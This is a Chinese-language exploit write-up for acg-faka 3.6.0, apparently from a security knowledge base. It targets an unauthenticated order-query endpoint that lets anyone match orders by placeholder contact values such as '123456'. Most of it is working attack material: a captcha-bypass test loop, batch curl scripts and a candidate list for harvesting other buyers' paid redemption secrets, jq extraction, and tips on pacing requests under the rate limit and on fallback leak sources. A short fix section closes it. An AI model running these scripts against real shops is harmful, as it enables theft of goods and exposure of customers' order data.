# acg-faka 3.6.0 /user/api/index/query：占位 contact 批量取货

## 0. 一句话
免登录查单接口 `/user/api/index/query` 无 owner 过滤、无图形验证码校验，`keywords` 按 `contact` 精确匹配全站订单。
发卡站允许买家把联系方式填成 `123456` 这类占位值 → 几个通用占位串即可批量命中他人已支付订单，`status=1` 且未设查单密码的订单直接回吐 `secret` 兑换凭证明文。

## 1. 指纹判定
- Cookie：`ACG-SHOP`
- 路由：`/user/api/<Controller>/<action>`（驼峰：`commodity` / `query` / `secret` / `stock` / `purchaseRecord`）
- 查单页：`/user/index/query`（页面本身不一定有验证码控件）
- 后台：`/admin`（异次元自家后台，主题常见 Haocang/獒藏）
- 同型站点判定基准另见知识库条目 `acg-faka 异次元发卡 免登录用户 API 访问控制模型与判定基准`（id=150）。

## 2. 前置条件
- 目标为 acg-faka（本文在 3.6.0 实测；3.5.5 同型接口同样存在，见 id=1123）。
- 本站 `query()` 未叠加图形验证码（**站点差异，必须逐站实测**）。
- 买家 `contact_type` 允许任意字符串（0=自定义），站内存在用 `123456` / `13800138000` 之类占位值下单的买家。
- 目标订单 `status=1`（已支付）且 `password` 为空（未设查单密码）。

## 3. 验证码存在性测试（先做，决定这条路通不通）
```bash
for c in 'keywords=X&page=1&limit=1' \
         'keywords=X&page=1&limit=1&captcha=0000' \
         'keywords=X&page=1&limit=1&captcha=0' \
         'keywords=X&page=1&limit=1&captcha='; do
  echo "== $c"
  curl -s -X POST https://TARGET/user/api/index/query \
    -H 'Content-Type: application/x-www-form-urlencoded' --data "$c"
  echo
done
```
- 四种变体响应一致、无「验证码错误」→ 本站不校验 captcha，可用。
- 任一变体回「验证码错误」→ 该站此路不通，转 `secret`（参数 `tradeNo`）或其它单号泄露面。

## 4. 占位 contact 批量取货

### 4.1 单发
```http
POST /user/api/index/query HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest

keywords=123456&page=1&limit=100
```
```bash
curl -s -X POST https://TARGET/user/api/index/query \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data 'keywords=123456&page=1&limit=100'
```

响应（命中，已脱敏）：
```json
{"code":200,"data":{"total":54,"list":[
  {"trade_no":"118261107104355563","status":1,"secret":"<REDACTED>",
   "contact":"123456","commodity_id":51,"amount":150.94,"pay_time":"2026-11-07 10:44:39"},
  {"trade_no":"...","status":0,"contact":"123456","commodity_id":51,"amount":43.09}
]}}
```
> 未支付单（`status=0`）的响应里**没有** `secret` 字段 —— 源码出口处 `if ($item['status'] != 1) unset($item['secret'])`，可据此区分。

### 4.2 批量候选 contact 清单
```bash
cat > contacts.txt <<'EOF'
123456
12345678
1234567890
111111
000000
13800138000
13900139000
1
test
null
-
无
EOF
while read k; do
  echo "== $k"
  curl -s -X POST https://TARGET/user/api/index/query \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode "keywords=$k" -d 'page=1&limit=100' \
  | tee "harvest_$k.json"
  sleep 25   # 限流 30 次/600s/IP，保守节流
done < contacts.txt
```
再对每个返回体抽 `status==1` 且存在 `secret` 的项：
```bash
jq -r '.data.list[] | select(.status==1 and has("secret")) | [.trade_no,.commodity_id,.amount,.contact,.secret] | @tsv' harvest_*.json | sort -u
```

### 4.3 交叉核对（第二条独立通道、独立限流桶）
```http
POST /user/api/index/secret HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

tradeNo=118261107104355563
```
```bash
curl -s -X POST https://TARGET/user/api/index/secret -d 'tradeNo=118261107104355563'
# {"code":200,"data":{"secret":"<REDACTED>","leave_message":"..."}}
```
与 `query` 返回的 `secret` 一致即坐实（两接口限流桶互不影响，可互为备份）。

### 4.4 阴性对照
```bash
curl -s -X POST https://TARGET/user/api/index/query -d 'keywords=000000&page=1&limit=100'
# {"code":200,"data":{"list":[],"total":0}}
```
`total=0` 说明是 `whereIn("contact", 候选)` 精确匹配，不是无条件回吐全表 —— 这一条必须提交，否则判据站不住。

## 5. 判据表
| 观察 | 结论 |
|---|---|
| 匿名（零 Cookie）200 且 `data.list` 非空，`contact`/`trade_no` 与请求身份无关 | 水平越权读取成立 |
| `status==1` 且无 `password` 字段、有 `secret` | 拿到他人已支付订单兑换凭证明文（可直接使用） |
| `status==0` 无 `secret` | 仅拿到订单元数据，不能宣称取货 |
| 有 `password:true` 无 `secret` | 订单设了查单密码，secret 被剥，放弃该单 |
| `keywords=000000` → `total=0` | 对照成立，证明是精确匹配而非全表 |
| 四种 captcha 变体一致 | 本站未叠加验证码校验 |

## 6. 源码依据（3.6.0 `app/Controller/User/Api/Index.php::query()`）
```php
$get->setColumn('id','trade_no','sku','secret','user_id','password',
                'amount','commodity_id','create_time','status','contact','race');
// 无任何 where('user_id', ...) / session 归属条件
if (preg_match('/^\d{18}$/', $keywords)) {
    $builder = $builder->where("trade_no", $keywords);
} else {
    $builder = $builder->whereIn("contact", $keywordsCandidates);
}
// 出口
if ($item['status'] != 1)      { unset($item['secret']); }
if (!empty($item['password'])) { $item['password'] = true; unset($item['secret']); }
```
- 限流：`Throttle::tooMany("query:ip:{$ip}", 30, 600)`；`secret` 为另一桶。
- 对照接口 `purchaseRecord/data` 强制 `where("owner", 当前 uid)`，匿名下 `total=0`，反证 `query` 少了 owner 过滤。

## 7. 失败/踩坑清单
1. **参数名**：是 `keywords`；错名不报缺参，统一回「未查询到相关信息」，别据此判「接口无害」。
2. **验证码是站点差异**：同版本不同站可能一个有一个没有，必须 §3 四变体实测，不能凭版本号推断。
3. **占位命中率取决于站点**：`contact_type=0` + 买家随手填假值才是大宗来源；若站点强制真实手机/邮箱且用户都填真值，命中率会掉，此时回到「单号/邮箱泄露面」（订单确认页、支付回跳 URL、截图、客服工单、Wayback）。
4. **别把「查自己的单」当漏洞**：必须读到与请求身份无关的 `contact`/`trade_no`，并附 `purchaseRecord/data` 对照。
5. **订单号不可枚举**：18 位纯数字，暴力无意义；占位 contact 才是一次命中几十单的入口。
6. **代理污染**：环境有 HTTP(S)_PROXY 时判定会失真，用 `curl --noproxy '*'` 或 `http.client` 直连。
7. **节流**：query 桶 30/600s；一次 `limit=100` 已经能拖出一大批，别为了刷量把 IP 打进封禁。

## 8. 影响与处置
- 影响：匿名批量读取他人订单的联系方式、金额、商品、支付状态；已支付且无查单密码的订单**等同于免支付取货**（拿到兑换凭证本身）。
- 严重度：critical（无需任何凭据、无需买家信息泄露，占位 contact 即可批量取货）。
- 修复方向：`query()` 增加买家归属校验（登录态 owner 或查单密码），前端强制验证码并在服务端校验；contact 落库时拒绝占位/弱值。